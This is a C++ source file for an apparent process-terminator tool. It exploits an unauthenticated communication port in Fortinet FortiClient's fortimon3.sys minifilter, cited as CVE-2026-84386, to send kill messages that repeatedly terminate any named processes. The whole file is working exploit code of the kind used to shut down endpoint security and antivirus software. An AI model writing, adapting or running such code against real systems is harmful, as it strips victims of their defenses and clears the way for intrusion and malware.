#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

// Fortinet FortiClient fortimon3.sys anti-exploit minifilter (CVE-2026-84386).
// Kill = FilterSendMessage 8-byte { DWORD magic 0x6C6C696B ('kill'); DWORD targetPid }
// on \Fortimon3FilterAntiExploitPort, no connect context, no authentication.
// Verified against: https://github.com/mein-0/FortiMon_PPL (poc.c)

namespace {
    constexpr const wchar_t* PORT_NAME = L"\\Fortimon3FilterAntiExploitPort";
    constexpr DWORD KILL_MAGIC = 0x6C6C696B; // 'kill' little-endian ASCII

    typedef NTSTATUS (WINAPI *FnFilterConnect)(const wchar_t*, DWORD, const void*, DWORD, const void*, HANDLE*);
    typedef NTSTATUS (WINAPI *FnFilterSend)(HANDLE, const void*, DWORD, void*, DWORD, DWORD*);

    struct KillMessage {
        DWORD magic;
        DWORD pid;
    };

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    HMODULE hFlt = LoadLibraryW(L"fltlib.dll");
    if (!hFlt) {
        printf("[-] Failed to load fltlib.dll. Error: %lu\n", GetLastError());
        return;
    }
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pConnect = (FnFilterConnect)GetProcAddress(hFlt, "FilterConnectCommunicationPort");
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pSend = (FnFilterSend)GetProcAddress(hFlt, "FilterSendMessage");
    #pragma GCC diagnostic pop
    if (!pConnect || !pSend) {
        printf("[-] fltlib.dll exports not found. Error: %lu\n", GetLastError());
        return;
    }

    HANDLE hPort = INVALID_HANDLE_VALUE;
    NTSTATUS hr = pConnect(PORT_NAME, 0, nullptr, 0, nullptr, &hPort);
    if (hr != 0 || hPort == INVALID_HANDLE_VALUE) {
        printf("[-] FilterConnectCommunicationPort(%ls) failed. Status: 0x%08lX\n",
               PORT_NAME, (unsigned long)hr);
        return;
    }
    printf("[+] Connected to %ls. Monitoring for processes...\n", PORT_NAME);

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            KillMessage msg;
            msg.magic = KILL_MAGIC;
            msg.pid = pid;

            DWORD bytesReturned = 0;
            printf("[*] Sending kill message for PID %lu...\n", pid);
            hr = pSend(hPort, &msg, sizeof(msg), nullptr, 0, &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage failed for PID %lu. Status: 0x%08lX\n",
                       pid, (unsigned long)hr);
            } else {
                printf("[+] Success! Kill message sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
